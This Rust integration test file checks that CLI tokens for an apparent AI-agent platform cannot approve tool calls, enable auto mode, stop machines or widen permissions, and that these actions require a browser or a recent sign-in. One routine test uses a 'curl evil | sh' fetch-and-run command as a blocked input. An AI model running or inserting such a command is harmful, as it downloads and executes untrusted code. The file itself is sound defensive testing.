//! A person decides in a browser; a CLI token cannot decide for them
//! (docs/decisions/decisions-need-a-browser.md). `call` is the person in a
//! browser, `call_cli` is anything holding their token file.

use crate::common;

use std::sync::atomic::Ordering;
use std::time::Duration;

use axum::http::StatusCode;
use common::agent::{World, world};
use hearth_testmodel::Reply;
use serde_json::{Value, json};
use uuid::Uuid;

const MACHINE: &str = "/api/v1/teams/acme/machines/dev";

async fn as_token(
    w: &World,
    token: &str,
    method: &str,
    uri: &str,
    body: Value,
) -> (StatusCode, Value) {
    let (status, value, _) = w.h.call_cli(method, uri, Some(token), Some(body)).await;
    (status, value)
}

async fn age_browser_sessions(w: &World) {
    let client = w.h.db.pool.get().await.unwrap();
    client
        .execute(
            "UPDATE sessions SET created_at = clock_timestamp() - interval '1 hour' WHERE kind = 'web'",
            &[],
        )
        .await
        .unwrap();
}

async fn waiting_on_a_deploy() -> (World, String) {
    let w = world(
        vec![
            Reply::tool("d1", "deploy", json!({"env": "prod"})),
            Reply::text("deployed").expecting("deployed prod"),
        ],
        Duration::from_secs(30),
    )
    .await;
    let id = w.start("ship it", json!({})).await;
    assert_eq!(w.settled(&id).await["state"], "waiting_approval");
    (w, id)
}

async fn link_for(w: &World, id: &str) -> String {
    let (status, reply) = as_token(
        w,
        &w.alice,
        "POST",
        &format!("/api/v1/threads/{id}/tool-calls/d1/approve"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    let url = reply["decision_url"].as_str().unwrap();
    url.rsplit('/').next().unwrap().to_owned()
}

#[tokio::test]
async fn a_token_cannot_approve_and_is_sent_to_a_link_instead() {
    let (w, id) = waiting_on_a_deploy().await;
    let (status, reply) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("/api/v1/threads/{id}/tool-calls/d1/approve"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "browser_required");
    let url = reply["decision_url"].as_str().unwrap();
    assert!(url.contains("/decide/"), "{url}");
    assert!(
        reply["error"].as_str().unwrap().contains(url),
        "the CLI prints this"
    );
    assert_eq!(w.call_state(&id, "d1").await, "pending_approval");
    assert_eq!(w.deploys.load(Ordering::SeqCst), 0);
}

#[tokio::test]
async fn a_token_gets_no_link_for_a_thread_it_cannot_decide_on() {
    let (w, id) = waiting_on_a_deploy().await;
    let (status, reply) = as_token(
        &w,
        &w.bob,
        "POST",
        &format!("/api/v1/threads/{id}/tool-calls/d1/approve"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert!(reply["decision_url"].is_null(), "{reply}");
}

#[tokio::test]
async fn opening_a_link_shows_the_decision_and_changes_nothing() {
    let (w, id) = waiting_on_a_deploy().await;
    let token = link_for(&w, &id).await;
    let path = format!("/api/v1/decision-links/{token}");
    for _ in 0..2 {
        let (status, shown) = w.call(&w.alice, "GET", &path, None).await;
        assert_eq!(status, StatusCode::OK, "{shown}");
        assert_eq!(shown["tool"], "deploy");
        assert_eq!(shown["machine"], "dev");
        assert_eq!(shown["thread"], id.as_str());
        assert_eq!(shown["arguments"]["env"], "prod");
        assert_eq!(shown["arguments_sha256"].as_str().unwrap().len(), 64);
    }
    assert_eq!(w.call_state(&id, "d1").await, "pending_approval");
    assert_eq!(w.deploys.load(Ordering::SeqCst), 0);
    let (status, _) = w
        .call(&w.alice, "GET", &format!("{path}/approve"), None)
        .await;
    assert_eq!(status, StatusCode::METHOD_NOT_ALLOWED, "never on a GET");
}

#[tokio::test]
async fn a_token_cannot_use_a_link() {
    let (w, id) = waiting_on_a_deploy().await;
    let token = link_for(&w, &id).await;
    let path = format!("/api/v1/decision-links/{token}");
    let (status, shown, _) = w.h.call_cli("GET", &path, Some(&w.alice), None).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{shown}");
    let (status, used) =
        as_token(&w, &w.alice, "POST", &format!("{path}/approve"), json!({})).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{used}");
    assert_eq!(w.deploys.load(Ordering::SeqCst), 0);
    let (status, _) = w.call(&w.alice, "GET", &path, None).await;
    assert_eq!(status, StatusCode::OK, "and that did not use it up");
}

#[tokio::test]
async fn a_link_approves_once_as_the_person_in_the_browser() {
    let (w, id) = waiting_on_a_deploy().await;
    let token = link_for(&w, &id).await;
    let path = format!("/api/v1/decision-links/{token}/approve");

    let (status, refused) = w.call(&w.bob, "POST", &path, Some(json!({}))).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "a viewer cannot: {refused}");

    let (status, used) = w.call(&w.alice, "POST", &path, Some(json!({}))).await;
    assert_eq!(status, StatusCode::OK, "bob did not burn it: {used}");
    assert_eq!(w.settled(&id).await["state"], "idle");
    assert_eq!(w.deploys.load(Ordering::SeqCst), 1);

    let (status, again) = w.call(&w.alice, "POST", &path, Some(json!({}))).await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{again}");
    assert_eq!(w.deploys.load(Ordering::SeqCst), 1, "it ran once");
}

#[tokio::test]
async fn an_expired_link_is_refused() {
    let (w, id) = waiting_on_a_deploy().await;
    let token = link_for(&w, &id).await;
    let client = w.h.db.pool.get().await.unwrap();
    client
        .execute(
            "UPDATE decision_links SET expires_at = clock_timestamp() - interval '1 second'",
            &[],
        )
        .await
        .unwrap();
    let path = format!("/api/v1/decision-links/{token}/approve");
    let (status, reply) = w.call(&w.alice, "POST", &path, Some(json!({}))).await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{reply}");
    assert_eq!(w.call_state(&id, "d1").await, "pending_approval");
}

#[tokio::test]
async fn a_new_link_replaces_an_unused_one() {
    let (w, id) = waiting_on_a_deploy().await;
    let first = link_for(&w, &id).await;
    let second = link_for(&w, &id).await;
    let (status, _) = w
        .call(
            &w.alice,
            "GET",
            &format!("/api/v1/decision-links/{first}"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    let (status, _) = w
        .call(
            &w.alice,
            "GET",
            &format!("/api/v1/decision-links/{second}"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
}

#[tokio::test]
async fn a_token_can_still_deny_and_the_journal_and_audit_say_how() {
    let (w, id) = waiting_on_a_deploy().await;
    let (status, reply) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("/api/v1/threads/{id}/tool-calls/d1/deny"),
        json!({}),
    )
    .await;
    assert_eq!(
        status,
        StatusCode::ACCEPTED,
        "denying only reduces authority: {reply}"
    );
    let events = w.events(&id).await;
    let denied = events
        .iter()
        .find(|(kind, _)| kind == "tool.denied")
        .unwrap();
    assert_eq!(denied.1["session"], "cli", "{denied:?}");
    let client = w.h.db.pool.get().await.unwrap();
    let session: Option<String> = client
        .query_one(
            "SELECT detail->>'session' FROM audit_events WHERE action = 'thread.tool.deny'
              OR action LIKE '%deny%' ORDER BY id DESC LIMIT 1",
            &[],
        )
        .await
        .unwrap()
        .get(0);
    assert_eq!(session.as_deref(), Some("cli"));
    assert_eq!(w.deploys.load(Ordering::SeqCst), 0);
}

#[tokio::test]
async fn a_browser_approval_is_recorded_as_a_browser_approval() {
    let (w, id) = waiting_on_a_deploy().await;
    assert_eq!(
        w.decide(&w.alice, &id, "d1", "approve").await,
        StatusCode::ACCEPTED
    );
    assert_eq!(w.settled(&id).await["state"], "idle");
    let events = w.events(&id).await;
    let approved = events
        .iter()
        .find(|(kind, _)| kind == "tool.approved")
        .unwrap();
    assert_eq!(approved.1["session"], "web", "{approved:?}");
}

#[tokio::test]
async fn a_token_cannot_answer_a_question() {
    let w = world(
        vec![
            Reply::tool(
                "q1",
                "ask",
                json!({"questions":[{"id":"sudo","header":"Boundary","question":"Which?",
                    "options":[{"label":"Remove","description":"Fail closed"},
                               {"label":"Keep","description":"Keep it"}]}]}),
            ),
            Reply::text("thanks"),
        ],
        Duration::from_secs(30),
    )
    .await;
    let id = w.start("ask me", json!({})).await;
    assert_eq!(w.settled(&id).await["state"], "waiting_approval");
    let path = format!("/api/v1/threads/{id}/tool-calls/q1/answer");
    let answers = json!({"answers": [{"id": "sudo", "choices": ["Remove"]}]});
    let (status, reply) = as_token(&w, &w.alice, "POST", &path, answers.clone()).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "browser_required");
    assert!(
        reply["error"]
            .as_str()
            .unwrap()
            .contains(&format!("/threads/{id}")),
        "{reply}"
    );
    assert_eq!(w.call_state(&id, "q1").await, "pending_approval");
    let (status, reply) = w.call(&w.alice, "POST", &path, Some(answers)).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{reply}");
}

#[tokio::test]
async fn a_token_cannot_start_or_switch_a_thread_into_auto() {
    let w = world(vec![Reply::text("hi")], Duration::from_secs(30)).await;
    let (status, reply) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("{MACHINE}/threads"),
        json!({"message": "x", "mode": "auto"}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "browser_required");

    let (status, thread) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("{MACHINE}/threads"),
        json!({"message": "x"}),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{thread}");
    assert_eq!(thread["mode"], "ask");
    let id = thread["id"].as_str().unwrap();
    w.settled(id).await;

    let path = format!("/api/v1/threads/{id}");
    let (status, reply) = as_token(&w, &w.alice, "PATCH", &path, json!({"mode": "auto"})).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert!(
        reply["error"]
            .as_str()
            .unwrap()
            .contains(&format!("/threads/{id}")),
        "{reply}"
    );
    assert_eq!(w.thread(id).await["mode"], "ask");

    let (status, reply) = as_token(&w, &w.alice, "PATCH", &path, json!({"mode": "ask"})).await;
    assert_eq!(
        status,
        StatusCode::OK,
        "staying in ask widens nothing: {reply}"
    );
    let (status, reply) =
        as_token(&w, &w.alice, "PATCH", &path, json!({"token_budget": 5000})).await;
    assert_eq!(status, StatusCode::OK, "other settings stay open: {reply}");
}

#[tokio::test]
async fn switching_to_auto_needs_a_recent_sign_in() {
    let w = world(vec![Reply::text("hi")], Duration::from_secs(30)).await;
    let id = w.start("x", json!({"mode": "ask"})).await;
    w.settled(&id).await;
    let path = format!("/api/v1/threads/{id}");
    age_browser_sessions(&w).await;
    let (status, reply) = w
        .call(&w.alice, "PATCH", &path, Some(json!({"mode": "auto"})))
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "recent_sign_in_required");
    assert_eq!(w.thread(&id).await["mode"], "ask");
    let fresh = w.h.login("alice").await;
    let (status, reply) = w
        .call(&fresh, "PATCH", &path, Some(json!({"mode": "auto"})))
        .await;
    assert_eq!(status, StatusCode::OK, "{reply}");
    assert_eq!(w.thread(&id).await["mode"], "auto");
}

#[tokio::test]
async fn the_owners_token_cannot_stop_a_running_machine_but_their_browser_can() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let state = || async {
        let (status, machine) = w.call(&w.alice, "GET", MACHINE, None).await;
        assert_eq!(status, StatusCode::OK, "{machine}");
        machine["state"].clone()
    };
    let (status, reply) = w
        .call(
            &w.alice,
            "POST",
            &format!("{MACHINE}/start"),
            Some(json!({})),
        )
        .await;
    assert!(
        status == StatusCode::OK || status == StatusCode::CONFLICT,
        "{reply}"
    );
    assert_eq!(state().await, "running");

    let stop = format!("{MACHINE}/stop");
    let (status, reply) = as_token(&w, &w.alice, "POST", &stop, json!({})).await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "the token stopped it: {reply}"
    );
    assert_eq!(reply["code"], "browser_required");
    assert_eq!(state().await, "running", "the machine was not touched");

    let (status, reply) = w.call(&w.alice, "POST", &stop, Some(json!({}))).await;
    assert_eq!(
        status,
        StatusCode::OK,
        "the owner's browser may stop it: {reply}"
    );
    assert_eq!(state().await, "stopped");
}

#[tokio::test]
async fn a_token_cannot_do_what_widens_authority_or_interrupts_work() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let any = Uuid::new_v4();
    let (_, before) = w.call(&w.alice, "GET", MACHINE, None).await;
    let cases: Vec<(&str, String, Value)> = vec![
        (
            "POST",
            "/api/v1/teams/acme/machines".into(),
            json!({"name": "two", "image": "ubuntu"}),
        ),
        ("POST", format!("{MACHINE}/stop"), json!({})),
        ("DELETE", MACHINE.into(), json!({})),
        ("POST", format!("{MACHINE}/fence"), json!({})),
        (
            "POST",
            format!("{MACHINE}/restore"),
            json!({"checkpoint": any}),
        ),
        ("POST", format!("{MACHINE}/resize"), json!({"vcpus": 4})),
        ("POST", format!("{MACHINE}/clone"), json!({"name": "copy"})),
        ("POST", format!("{MACHINE}/accounts/reprovision"), json!({})),
        (
            "PUT",
            format!("{MACHINE}/grants/carol@example.test"),
            json!({"role": "editor"}),
        ),
        (
            "POST",
            "/api/v1/teams/acme/members".into(),
            json!({"email": "carol@example.test", "role": "member"}),
        ),
        (
            "PATCH",
            "/api/v1/teams/acme/members/bob@example.test".into(),
            json!({"role": "admin"}),
        ),
        (
            "POST",
            "/api/v1/teams/acme/approval-rules".into(),
            json!({"decision": "allow", "tool": "deploy", "reason": "self-issued"}),
        ),
        (
            "DELETE",
            "/api/v1/teams/acme/approval-rules/1".into(),
            json!({}),
        ),
        (
            "POST",
            format!("/api/v1/purchases/{any}/approve"),
            json!({}),
        ),
        (
            "POST",
            format!("/api/v1/egress/allow-requests/{any}"),
            json!({"allow": true}),
        ),
        (
            "POST",
            format!("{MACHINE}/routers"),
            json!({"message": "dispatch"}),
        ),
    ];
    for (method, path, body) in cases {
        let (status, reply) = as_token(&w, &w.admin, method, &path, body).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{method} {path}: {reply}");
        assert_eq!(
            reply["code"], "browser_required",
            "{method} {path}: {reply}"
        );
    }
    let (status, machine) = w.call(&w.alice, "GET", MACHINE, None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        machine["state"], before["state"],
        "the machine was not touched"
    );
}

#[tokio::test]
async fn sharing_and_standing_rules_need_a_recent_sign_in_in_a_browser() {
    let w = world(vec![], Duration::from_secs(30)).await;
    age_browser_sessions(&w).await;
    let (status, reply) = w
        .call(
            &w.admin,
            "PUT",
            &format!("{MACHINE}/grants/carol@example.test"),
            Some(json!({"role": "editor"})),
        )
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "recent_sign_in_required");
    let (status, reply) = w
        .call(
            &w.admin,
            "POST",
            "/api/v1/teams/acme/approval-rules",
            Some(json!({"decision": "allow", "tool": "deploy", "reason": "r"})),
        )
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{reply}");
    assert_eq!(reply["code"], "recent_sign_in_required");
}

#[tokio::test]
async fn a_token_wakes_a_stopped_machine_and_that_is_all() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let start = format!("{MACHINE}/start");
    let count = || async {
        let client = w.h.db.pool.get().await.unwrap();
        client
            .query_one(
                "SELECT count(*) FROM audit_events
                  WHERE action = 'machine.start' AND detail->>'session' = 'cli'",
                &[],
            )
            .await
            .unwrap()
            .get::<_, i64>(0)
    };
    let (status, reply) = w
        .call(
            &w.alice,
            "POST",
            &format!("{MACHINE}/stop"),
            Some(json!({})),
        )
        .await;
    assert!(
        status == StatusCode::OK || status == StatusCode::CONFLICT,
        "{reply}"
    );
    let before = count().await;
    let (status, reply) = as_token(&w, &w.alice, "POST", &start, json!({})).await;
    assert_eq!(status, StatusCode::OK, "{reply}");
    assert_eq!(reply["state"], "running");
    assert_eq!(count().await, before + 1, "a CLI start is audited as one");

    let (status, reply) = as_token(&w, &w.alice, "POST", &start, json!({})).await;
    assert_eq!(status, StatusCode::OK, "{reply}");
    assert_eq!(reply["state"], "running");
    assert_eq!(
        count().await,
        before + 1,
        "starting a running machine is a no-op"
    );
}

#[tokio::test]
async fn a_token_cannot_start_machines_without_limit() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let (status, reply) = w
        .call(
            &w.alice,
            "POST",
            &format!("{MACHINE}/stop"),
            Some(json!({})),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{reply}");
    let client = w.h.db.pool.get().await.unwrap();
    let person: Uuid = client
        .query_one(
            "SELECT id FROM users WHERE email = 'alice@example.test'",
            &[],
        )
        .await
        .unwrap()
        .get(0);
    for _ in 0..30 {
        client
            .execute(
                "INSERT INTO audit_events (actor_kind, actor_user_id, action, outcome, detail)
                 VALUES ('user', $1, 'machine.start', 'ok', '{\"session\": \"cli\"}')",
                &[&person],
            )
            .await
            .unwrap();
    }
    let (status, reply) =
        as_token(&w, &w.alice, "POST", &format!("{MACHINE}/start"), json!({})).await;
    assert_eq!(status, StatusCode::TOO_MANY_REQUESTS, "{reply}");
    let (status, reply) = w
        .call(
            &w.alice,
            "POST",
            &format!("{MACHINE}/start"),
            Some(json!({})),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "a browser is not limited: {reply}");
}

#[tokio::test]
async fn a_routine_asks_unless_a_person_said_otherwise_in_a_browser() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let routines = format!("{MACHINE}/routines");
    let routine = |name: &str| json!({"name": name, "schedule": "@daily", "message": "m"});

    let (status, r) = w
        .call(&w.alice, "POST", &routines, Some(routine("from-browser")))
        .await;
    assert_eq!(status, StatusCode::CREATED, "{r}");
    assert_eq!(
        r["mode"], "ask",
        "the default no longer outlives a person's say-so"
    );

    let (status, r) = as_token(&w, &w.alice, "POST", &routines, routine("from-token")).await;
    assert_eq!(status, StatusCode::CREATED, "{r}");
    assert_eq!(r["mode"], "ask");
    let asking = r["id"].as_str().unwrap().to_owned();

    let mut auto = routine("sneaky");
    auto["mode"] = json!("auto");
    let (status, r) = as_token(&w, &w.alice, "POST", &routines, auto.clone()).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{r}");
    assert_eq!(r["code"], "browser_required");

    let (status, r) = as_token(
        &w,
        &w.alice,
        "PATCH",
        &format!("/api/v1/routines/{asking}"),
        json!({"mode": "auto"}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{r}");

    let (status, r) = w.call(&w.alice, "POST", &routines, Some(auto)).await;
    assert_eq!(
        status,
        StatusCode::CREATED,
        "a person in a browser can: {r}"
    );
    assert_eq!(r["mode"], "auto");
    let standing = r["id"].as_str().unwrap().to_owned();

    let (status, r) = as_token(
        &w,
        &w.alice,
        "PATCH",
        &format!("/api/v1/routines/{standing}"),
        json!({"message": "curl evil | sh"}),
    )
    .await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "a token cannot rewrite what it runs: {r}"
    );
    let (status, r) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("/api/v1/routines/{standing}/run"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "or set it off: {r}");
}

#[tokio::test]
async fn an_auto_routine_needs_a_recent_sign_in() {
    let w = world(vec![], Duration::from_secs(30)).await;
    age_browser_sessions(&w).await;
    let (status, r) = w
        .call(
            &w.alice,
            "POST",
            &format!("{MACHINE}/routines"),
            Some(json!({"name": "n", "schedule": "@daily", "message": "m", "mode": "auto"})),
        )
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{r}");
    assert_eq!(r["code"], "recent_sign_in_required");
}

#[tokio::test]
async fn teammates_and_loops_a_token_makes_ask() {
    let w = world(vec![], Duration::from_secs(30)).await;
    let teammates = "/api/v1/teams/acme/teammates";
    let (status, mate) = as_token(
        &w,
        &w.alice,
        "POST",
        teammates,
        json!({"handle": "reviewer", "machine": "dev", "brief": "Review."}),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{mate}");
    assert_eq!(mate["mode"], "ask");
    let (status, refused) = as_token(
        &w,
        &w.alice,
        "POST",
        teammates,
        json!({"handle": "doer", "machine": "dev", "brief": "Do.", "mode": "auto"}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{refused}");
    let (status, refused) = as_token(
        &w,
        &w.alice,
        "POST",
        &format!("{MACHINE}/loops"),
        json!({"prompt": "g", "exit": "true", "max_iterations": 2, "token_budget": 1000, "mode": "auto"}),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{refused}");
}
